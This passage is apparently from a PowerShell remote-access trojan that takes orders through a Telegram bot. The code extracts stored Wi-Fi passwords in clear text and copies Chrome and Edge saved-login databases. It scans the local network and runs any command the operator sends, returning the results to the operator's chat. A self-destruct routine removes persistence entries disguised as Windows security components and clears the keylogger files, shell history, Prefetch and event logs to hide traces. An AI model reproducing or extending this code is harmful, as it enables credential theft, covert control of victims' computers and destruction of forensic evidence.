                    try { $ext = (Invoke-RestMethod (d "aHR0cHM6Ly9hcGkuaXBpZnkub3JnP2Zvcm1hdD1qc29u") -UseBasicParsing).ip } catch { $ext = "?" }
                    $adapters = Get-NetIPConfiguration | Where-Object { $_.IPv4Address -ne $null -and $_.InterfaceAlias -notlike "*vEthernet*" -and $_.InterfaceAlias -notlike "*Loopback*" -and $_.InterfaceAlias -notlike "*Virtual*" -and $_.IPv4Address.IPAddress -notlike "169.254.*" }
                    $lines = @("External IP: $ext", "", "=== Adapters ===")
                    foreach ($a in $adapters) { $lines += "$($a.InterfaceAlias): $($a.IPv4Address.IPAddress)  GW: $($a.IPv4DefaultGateway.NextHop)" }
                    $out = $lines -join "`n"
                }
                elseif ($cmd -eq "!wifiip") {
                    $lines = @()
                    Get-NetIPConfiguration | ForEach-Object { $lines += "Name: $($_.InterfaceAlias)`n  IPv4: $($_.IPv4Address.IPAddress)`n  GW: $($_.IPv4DefaultGateway.NextHop)`n  DNS: $($_.DNSServer.ServerAddresses -join ', ')" }
                    $lines += ""; $lines += (netsh wlan show interfaces) -join "`n"
                    $out = $lines -join "`n"
                }
                elseif ($cmd -eq "!wifi") {
                    $profiles = (netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object { ($_ -split ":")[1].Trim() }
                    $r = @()
                    foreach ($p in $profiles) {
                        $dd = netsh wlan show profile name="$p" key=clear
                        $pw = ($dd | Select-String "Key Content" | ForEach-Object { ($_ -split ":")[1].Trim() })
                        $r += if ($pw) { "$p | $pw" } else { "$p | (none)" }
                    }
                    $out = if ($r.Count -eq 0) { "no profiles" } else { $r -join "`n" }
                }
                elseif ($cmd -eq "!wificlients") {
                    try {
                        $clients = Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.State -ne 'Unreachable' -and $_.IPAddress -notlike "224.*" -and $_.IPAddress -notlike "255.*" -and $_.IPAddress -notlike "169.254.*" }
                        $lines = @("=== Devices on local network ===")
                        foreach ($c in $clients) {
                            $hn = try { [System.Net.Dns]::GetHostEntry($c.IPAddress).HostName } catch { "" }
                            $lines += "$($c.IPAddress) | $($c.LinkLayerAddress) | $($c.State) | $hn"
                        }
                        $out = $lines -join "`n"
                    } catch { $out = "wificlients error: $($_.Exception.Message)" }
                }
                elseif ($cmd -eq "!browser") {
                    $o = @()
                    $paths = @("$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data")
                    foreach ($lp in $paths) { if (Test-Path $lp) { $tmp = "$env:TEMP\ld_$(Get-Random).db"; Copy-Item $lp $tmp -Force; $o += "copied: $tmp ($((Get-Item $tmp).Length) b)" } }
                    $out = if ($o.Count -eq 0) { "no browser DB" } else { $o -join "`n" }
                }
                elseif ($cmd -eq "!sysinfo") {
                    $os = Get-CimInstance Win32_OperatingSystem
                    $cs = Get-CimInstance Win32_ComputerSystem
                    $cpu = Get-CimInstance Win32_Processor
                    $gpu = Get-CimInstance Win32_VideoController | Select-Object -First 1
                    $disk = Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'"
                    $up = (Get-Date) - $os.LastBootUpTime
                    $out = "=== SYSTEM ==="
                    $out += "`nHost: $id"
                    $out += "`nUser: $env:USERNAME"
                    $out += "`nOS: $($os.Caption) $($os.Version)"
                    $out += "`nUptime: $($up.Days)d $($up.Hours)h $($up.Minutes)m"
                    $out += "`n`n=== CPU ==="
                    $out += "`n$($cpu.Name)"
                    $out += "`nCores: $($cpu.NumberOfCores) / Threads: $($cpu.NumberOfLogicalProcessors)"
                    $out += "`n`n=== RAM ==="
                    $out += "`nTotal: $([math]::Round($cs.TotalPhysicalMemory/1GB,2)) GB"
                    $out += "`nFree: $([math]::Round($os.FreePhysicalMemory/1MB,2)) GB"
                    $out += "`n`n=== GPU ==="
                    $out += "`n$($gpu.Name)"
                    $out += "`nVRAM: $([math]::Round($gpu.AdapterRAM/1GB,2)) GB"
                    $out += "`n`n=== DISK C: ==="
                    $out += "`nTotal: $([math]::Round($disk.Size/1GB,2)) GB"
                    $out += "`nFree: $([math]::Round($disk.FreeSpace/1GB,2)) GB"
                }
                elseif ($cmd -eq "!clean") {
                    Remove-Item "$env:TEMP\ss_*.png","$env:TEMP\mic_*.wav","$env:TEMP\cam_*.jpg","$env:TEMP\ld_*.db","$env:TEMP\vid_*.mp4","$env:TEMP\auto_mic_*.wav","$env:TEMP\auto_cam_*.jpg" -Force -ErrorAction SilentlyContinue
                    $out = "temp cleaned"
                }
                elseif ($cmd -eq "!selfdestruct") {
                    api_post $mSend @{ chat_id = $chat_id; text = "[$id] self-destructing..." } | Out-Null
                    Start-Sleep -Seconds 2
                    try { Stop-AutoLoop | Out-Null } catch {}
                    try { Stop-KeyLogger | Out-Null } catch {}
                    Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsSecurityHealth" -ErrorAction SilentlyContinue
                    Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsDefenderHealth" -ErrorAction SilentlyContinue
                    Remove-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsSecurityHealth" -ErrorAction SilentlyContinue
                    schtasks /delete /tn "WindowsHealthMonitor" /f 2>&1 | Out-Null
                    Remove-Item $persistPath -Force -ErrorAction SilentlyContinue
                    Remove-Item "$env:APPDATA\Microsoft\Windows\wd.ps1" -Force -ErrorAction SilentlyContinue
                    Remove-Item $keylogPath -Force -ErrorAction SilentlyContinue
                    Remove-Item "$env:TEMP\kl_*.log" -Force -ErrorAction SilentlyContinue
                    Remove-Item "$env:TEMP\ss_*.png","$env:TEMP\mic_*.wav","$env:TEMP\cam_*.jpg","$env:TEMP\ld_*.db","$env:TEMP\vid_*.mp4","$env:TEMP\auto_mic_*.wav","$env:TEMP\auto_cam_*.jpg" -Force -ErrorAction SilentlyContinue
                    Remove-Item "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Force -ErrorAction SilentlyContinue
                    Remove-Item "C:\Windows\Prefetch\*" -Force -ErrorAction SilentlyContinue
                    try { wevtutil cl System 2>&1 | Out-Null; wevtutil cl Application 2>&1 | Out-Null } catch {}
                    $sp = $MyInvocation.MyCommand.Path
                    if ($sp -and (Test-Path $sp)) {
                        $bat = "$env:TEMP\sd_$(Get-Random).bat"
                        @"
@echo off
timeout /t 2 /nobreak >nul
del /f /q "$sp" >nul 2>&1
del /f /q "$persistPath" >nul 2>&1
del /f /q "%~f0" >nul 2>&1
"@ | Out-File $bat -Encoding ASCII
                        Start-Process "cmd.exe" -ArgumentList "/c `"$bat`"" -WindowStyle Hidden
                    }
                    Start-Sleep -Seconds 1
                    exit
                }
                elseif ($cmd -eq "!autoloop start") { $out = Start-AutoLoop }
                elseif ($cmd -eq "!autoloop stop") { $out = Stop-AutoLoop }
                elseif ($cmd -eq "!autoloop") { $out = "autoloop: " + $(if ($global:autoLoopRunning) { "running" } else { "stopped" }) }
                elseif ($cmd -eq "!exit") { api_post $mSend @{ chat_id = $chat_id; text = "[$id] bye" } | Out-Null; exit }
                elseif ($cmd.StartsWith("!")) { $out = "unknown: $cmd" }
                else { $out = Invoke-Expression $cmd 2>&1 | Out-String }

                if ($out.Length -gt 4000) { $out = $out.Substring(0,4000) + "..." }
                if ($out.Trim() -eq "") { $out = "[ok]" }
                api_post $mSend @{ chat_id = $chat_id; text = "[$id]`n$out" } | Out-Null
            }
        }
    } catch {}
    Start-Sleep -Seconds 2
}
